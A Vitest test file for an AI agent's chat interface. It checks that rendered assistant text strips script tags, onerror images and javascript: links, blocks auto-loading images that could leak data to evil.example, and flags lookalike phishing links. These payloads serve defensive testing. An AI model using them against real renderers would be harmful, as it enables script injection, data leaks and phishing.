import { describe, expect, it, vi } from "vitest";
import { createElement } from "react";
import { renderToStaticMarkup } from "react-dom/server";

vi.mock("server-only", () => ({}));

import type { Approval, Message, Step } from "@/agent/lib/core/types";
import { MessageView } from "./Messages";
import { linkNote, Prose } from "./Prose";
import { Steps } from "./Steps";
import { ago, appsInWork, bytes, duration, greeting, memorySize } from "@/agent/components/shell/words";

const html = (text: string) => renderToStaticMarkup(createElement(Prose, { text }));

describe("what the assistant writes", () => {
  it("shows formatting, never raw HTML", () => {
    const page = html("**Done.** <script>alert(1)</script> <img src=x onerror=alert(1)>");
    expect(page).toContain("<strong>Done.</strong>");
    expect(page).not.toContain("<script");
    expect(page).not.toContain("<img");
  });

  it("says that it was stopped, also before its first word, and why if it wasn't the owner", () => {
    const answer = (change: Partial<Message>) => renderToStaticMarkup(createElement(MessageView, {
      message: { id: "m", conversationId: "c", role: "assistant", content: "", steps: [], status: "stopped", model: null, createdAt: 0, finishedAt: 1, ...change },
      approvals: new Map(), onApproval: () => {}, onStopHelper: () => {},
    }));
    expect(answer({})).toContain("Stopped");
    expect(answer({ content: "Both have" })).toMatch(/Both have.*Stopped/);
    expect(answer({ problem: "It was restarted." })).not.toContain("Stopped");
    expect(answer({ status: "done", content: "Both have" })).not.toContain("Stopped");
  });

  it.each([
    ["done", "Done", "Done with your OK"],
    ["failed", "Didn't work", "You said OK, but it didn't work"],
    ["expired", "Not done", "Too old to answer"],
    ["refused", "Not done", "You said no"],
  ] as const)("shows a later %s decision on the card and the step after the turn has ended", (status, label, words) => {
    const step: Step = { id: "s", state: "waiting", title: "Restart shop", approvalId: "a", startedAt: 0, ms: null };
    const approval = { id: "a", status, plan: { title: step.title } } as Approval;
    const page = renderToStaticMarkup(createElement(MessageView, {
      message: { id: "m", conversationId: "c", role: "assistant", content: "", steps: [step], status: "done", model: null, createdAt: 0, finishedAt: 1 },
      approvals: new Map([["a", approval]]), onApproval: () => {}, onStopHelper: () => {},
    })).replaceAll("&#x27;", "'");
    expect(page).toContain(`aria-label="${label}"`);
    expect(page).toContain(words);
    expect(page).not.toMatch(/waiting|<form/i);
    expect(step.state).toBe("waiting");
  });

  it("says why there is no answer yet, if that is known", () => {
    const answer = (note?: string, steps: Partial<Step>[] = []) => renderToStaticMarkup(createElement(MessageView, {
      message: { id: "m", conversationId: "c", role: "assistant", content: "", steps: steps as Step[], status: "streaming", model: null, createdAt: 0, finishedAt: null },
      approvals: new Map(), onApproval: () => {}, onStopHelper: () => {}, note,
    }));
    expect(answer()).toContain("Thinking");
    expect(answer("Granite 4 is reading: about 2 minutes left")).toContain("Granite 4 is reading: about 2 minutes left");
    expect(answer("OpenAI has a problem right now. Try again in a while.")).toContain("OpenAI has a problem right now. It is asked again.");
    // What runs says it already.
    const step = { id: "s", title: "Read the log", startedAt: 0, ms: null };
    expect(answer(undefined, [{ ...step, state: "running" }])).not.toContain("Thinking");
    expect(answer(undefined, [{ ...step, state: "done" }])).toContain("Thinking");
  });

  it("does not load pictures by itself, because that tells their server something", () => {
    const page = html("![chart](https://evil.example/p.png?secret=1)");
    expect(page).not.toContain("<img");
    expect(page).toContain("Open the picture: chart");
    expect(html("![bank.example](https://evil.example/p.png)")).toContain("(goes to evil.example)");
  });

  it("has one link where a picture is one: a page can't have a link in another", () => {
    const page = html("[![bank.example](https://pictures.example/b.png)](https://evil.example/)");
    expect(page.match(/<a /g)).toHaveLength(1);
    expect(page).toContain('href="https://evil.example/"');
    expect(page).toContain("bank.example</a>");
    expect(page).toContain("(goes to evil.example)");
    expect(html("[![](https://pictures.example/b.png)](https://shop.example/)")).toContain(">Picture</a>");
  });

  it("drops links that would run code", () => {
    expect(html("[click](javascript:alert(1))")).not.toContain("javascript:");
  });

  it("says where a link goes when its text names another site", () => {
    expect(html("[bank.example](https://evil.example/login)")).toContain("(goes to evil.example)");
    expect(linkNote("https://shop.example/hours", "shop.example")).toBeNull();
    expect(linkNote("https://shop.example/hours", "the page")).toBeNull();
    expect(linkNote("/agent/apps", "app.example")).toBeNull();
  });

  it("compares whole addresses: one that only looks like the real one is told apart", () => {
    const goes = (text: string, href: string) => linkNote(href, text);
    expect(goes("amazon.com", "https://mazon.com/login")).toBe("mazon.com");
    expect(goes("www.amazon.com", "https://mazon.com/login")).toBe("mazon.com");
    expect(goes("https://github.com/", "https://hub.com/")).toBe("hub.com");
    expect(goes("paypal.com/evil.example", "https://evil.example/")).toBe("evil.example");
    expect(goes("https://paypal.com@evil.example/", "https://evil.example/")).toBe("evil.example");
    expect(goes("paypal\u200b.com", "https://evil.example/")).toBe("evil.example");
    expect(goes("evil.example, the shop of bank.example", "https://evil.example/")).toBe("evil.example");
    for (const text of ["paypal.com:443/login", "paypal.com: sign in", "paypal.com://login", "//paypal.com/login", "https:\\\\paypal.com", "paypal\u3002com", "localhost:3000"]) {
      expect([text, goes(text, "https://evil.example/")]).toEqual([text, "evil.example"]);
    }
    // Letters of another alphabet that look like ours.
    expect(goes("\u0430mazon.com", "https://\u0430mazon.com/")).toBe("xn--mazon-3ve.com");
  });

  it("says nothing about a link that goes where it says", () => {
    for (const text of ["shop.example", "www.shop.example", "https://shop.example/hours?day=1#now", "SHOP.example", "shop.example:8443/x", "See shop.example.", "shop.example: the hours", "the shop", "3.14", "Open it", "e.g. this one"]) {
      expect([text, linkNote("https://shop.example:8443/hours", text)]).toEqual([text, null]);
    }
    expect(linkNote("https://www.shop.example/", "shop.example")).toBeNull();
    expect(linkNote("http://192.0.2.7:3000/", "192.0.2.7:3000")).toBeNull();
    expect(linkNote("mailto:sam@shop.example", "sam@shop.example")).toBeNull();
    expect(linkNote("mailto:eve@evil.example", "sam@shop.example")).toBe("evil.example");
    expect(linkNote("//evil.example/x", "shop.example")).toBe("evil.example");
    expect(linkNote("http://%zz", "shop.example")).toBeNull();
  });
});

describe("what was done for an answer", () => {
  it("is shown whole: the end of a line is often what matters", () => {
    const title = "Put summer-menu online: it opens at summer-menu.localhost";
    const page = renderToStaticMarkup(createElement(Steps, { finished: true, steps: [{ id: "a", title, state: "done", startedAt: 0, ms: 15_000 }] }));
    expect(page).toContain(title);
    expect(page).not.toContain("truncate");
  });
});

describe("words", () => {
  it("rounds times and sizes the way people say them", () => {
    expect([200, 1400, 61_000, 60_000, 720_000].map(duration)).toEqual(["< 1 s", "1 s", "1 min 1 s", "1 min", "12 min"]);
    expect([900, 12_000_000, 2_600_000_000, 999_999].map(bytes)).toEqual(["900 B", "12 MB", "2.6 GB", "1 MB"]);
    // What a computer sold with 16 GB says about itself, and a limit of 512 MB.
    expect([16_868_503_552, 9_167_392_768, 536_870_912].map(memorySize)).toEqual(["16 GB", "8.5 GB", "512 MB"]);
  });

  it("says when it was", () => {
    const now = new Date(2026, 11, 26, 15, 0).getTime();
    expect(ago(now - 10_000, now)).toBe("just now");
    expect(ago(now - 5 * 60_000, now)).toBe("5 min ago");
    expect(ago(now - 3 * 3_600_000, now)).toBe("3 h ago");
    // By the calendar, not by 24 hours.
    expect(ago(now - 16 * 3_600_000, now)).toBe("yesterday");
    expect(ago(now - 3 * 86_400_000, now)).toBe("3 days ago");
  });

  it("greets by the clock", () => {
    expect([3, 8, 14, 21].map(greeting)).toEqual(["Hello.", "Good morning.", "Good afternoon.", "Good evening."]);
  });

  it("runs the rails to the apps that are being worked on", () => {
    const step = (id: string, state: "running" | "done") => ({ id: `${id}${state}`, title: "", state, startedAt: 0, ms: null, target: { kind: "application" as const, id, name: id } });
    expect(appsInWork([step("a", "done"), step("b", "running"), step("b", "running")])).toEqual(["b"]);
  });
});
